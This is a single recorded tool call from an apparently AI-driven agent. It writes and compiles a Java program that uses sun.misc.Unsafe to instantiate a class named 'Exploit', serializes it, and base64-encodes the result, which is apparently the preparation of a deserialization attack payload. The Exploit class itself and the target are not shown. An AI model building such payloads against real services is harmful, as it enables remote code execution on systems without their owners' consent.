# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,2","command":"cd /tmp/exp\n# Write source files with explicit paths\ncat \u003e Ser.java \u003c\u003c 'JEOF'\nimport java.io.*;\nimport java.lang.reflect.*;\npublic class Ser {\n    public static void main(String[] a) throws Exception {\n        Class\u003c?\u003e c = Class.forName(\"Exploit\");\n        Field f = sun.misc.Unsafe.class.getDeclaredField(\"theUnsafe\");\n        f.setAccessible(true);\n        sun.misc.Unsafe u = (sun.misc.Unsafe) f.get(null);\n        Object o = u.allocateInstance(c);\n        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream(\"exp.ser\"));\n        oos.writeObject(o);\n        oos.close();\n        System.out.println(\"serialized OK\");\n    }\n}\nJEOF\n# find javac\nJAVAC=$(find /usr/lib/jvm -name javac -type f 2\u003e/dev/null | head -1)\necho \"javac: $JAVAC\"\nif [ -z \"$JAVAC\" ]; then\n  # jdk may be jre only; try sdkman or apt path\n  ls /usr/lib/jvm/*/bin/ 2\u003e/dev/null | head -30\n  exit 2\nfi\n$JAVAC -d . Exploit.java Ser.java 2\u003e\u00261 | head -5\njava -cp . Ser\nls -la exp.ser \u0026\u0026 base64 -w0 exp.ser \u003e exp.b64 \u0026\u0026 wc -c exp.b64","timeout":60},"identifier":"java_ser_unsafe_alloc"}
```

